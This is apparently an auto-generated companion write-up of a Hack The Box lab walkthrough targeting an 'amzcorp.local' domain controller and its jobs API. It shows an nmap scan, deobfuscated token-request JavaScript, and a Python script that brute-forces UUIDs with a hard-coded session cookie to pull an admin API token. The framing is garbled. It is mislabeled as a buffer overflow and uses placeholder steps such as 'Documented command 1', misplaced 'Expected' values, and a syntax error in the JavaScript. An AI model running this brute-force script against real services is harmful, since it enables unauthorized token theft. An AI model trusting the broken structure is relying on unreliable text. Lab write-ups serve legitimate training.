# Imported HTML

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-066861B437B5B240`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut2/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut2/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF 11
**Difficulty:** 

## Description

Public ctf 11 write-up for Imported HTML.

## Concept

Public ctf 11 write-up for Imported HTML.

## Objective

Reproduce the documented solution for Imported HTML and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, curl, wget, netcat, python, pwntools, gdb, strings, file, binwalk, john, radare2, ltrace, git, smbclient, crackmapexec

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
# Nmap 7.95 scan initiated Fri Aug 1 16:10:17 2025 as: /usr/lib/nmap/nmap --privileged -sC -sV -Pn -oN ./nmap.txt {target_ip}
Nmap scan report for {target_ip}
Host is up (0.20s latency).
Not shown: 986 closed tcp ports (reset)
PORT STATE SERVICE VERSION
53/tcp open domain Simple DNS Plus
80/tcp open http Apache httpd 2.4.52 ((Win64))
|_http-server-header: Apache/2.4.52 (Win64)
| http-methods:
|_ Potentially risky methods: TRACE
|_http-title: Site doesn't have a title (text/html).
88/tcp open kerberos-sec Microsoft Windows Kerberos (server time: 2025-08-01 07:33:47Z)
135/tcp open msrpc Microsoft Windows RPC
139/tcp open netbios-ssn Microsoft Windows netbios-ssn
389/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: amzcorp.local0., Site: Default-First-Site-Name)
445/tcp open microsoft-ds?
464/tcp open kpasswd5?
593/tcp open ncacn_http Microsoft Windows RPC over HTTP 1.0
636/tcp open tcpwrapped
2179/tcp open vmrdp?
3268/tcp open ldap Microsoft Windows Active Directory LDAP (Domain: amzcorp.local0., Site: Default-First-Site-Name)
3269/tcp open tcpwrapped
5985/tcp open http Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: Host: DC01; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: -8h37m12s
| smb2-security-mode:
| 3:1:1:
|_ Message signing enabled and required
| smb2-time:
| date: 2025-08-01T07:34:23
|_ start_date: N/A

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Fri Aug 1 16:11:52 2025 -- 1 IP address (1 host up) scanned in 95.04 seconds
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ──(wither㉿localhost)-[~/Templates/htb-labs/AWS]
└─$ curl {target_ip}

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** https://lelinhtinh.github.io/de4js/

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
function GetToken() {
 var uuid = document.getElementById('uuid');
 var username = document.getElementById('username');
 var api_token = document.getElementById('api_token');
 var output = document.getElementById('output');
 output.innerHTML = '';
 if (username.value == "") {
 output.innerHTML = "Username value cannot be empty!";
 setTimeout(() => {
 document.getElementById('closeAlert');
 }, 2000);
 return;
 }
 xhr.open('POST', '/api/v4/tokens/get');
 xhr.responseType = 'json';
 xhr.onload = function (e) {
 if (this.status == 200) {
 api_token.append(this.response['token']);
 }
 };
 data = btoa('{"get_token": "True", "uuid":' + uuid ',"username":' + username + '}');
 xhr.send({
 "data": data
 });
}

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```text
#!/usr/bin/python3
import requests, base64, sys
from pwn import log

bar = log.progress("uuid")

target = "http://jobs.amzcorp.local/api/v4/tokens/get"

cookies = {"session": ".eJw9jsFOxDAMRP8lZ4SSOI7jPfETnCsntbUV210p7YoD4t8xEuLoNzOe-QqLTT2u4XLOp76EZVvDJXAfWIsVgArSKdbUejKIIysaQqzOCWkVaClDYZDM2AxL1EFGKmLCCbhFUqiRqGSJhUptjKiYkknNPfJQBBMlIV575hpHRZMMwYc8D51_a2p1MI5py_n40Lsj6yD-FFtNYmycUlrX0qKNUnJmH4OJOnbP6S7bzSOf23nV-Xbqcb6Ox-7KfNzUhXcvOvz8LbzLrv_e8P0DcztSHw.aIxvRg.-Dq4a-wg-j2elumv1KAZ5B7EycQ"} 

headers = {"Content-Type": "application/json"}

for uuid in range(0,1000):
 data = '{"get_token": "True", "uuid": "%d", "username": "admin"}' % uuid
 json = {"data": base64.b64encode(data.encode())}

 request = requests.post(target, headers=headers, cookies=cookies, json=json)
 bar.status(uuid)

 if "Invalid" not in request.text:
 print(request.text.strip())
 bar.success(uuid)
 sys.exit(0)
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut2/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/fortresses/AWS/Tutorial/tut2/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
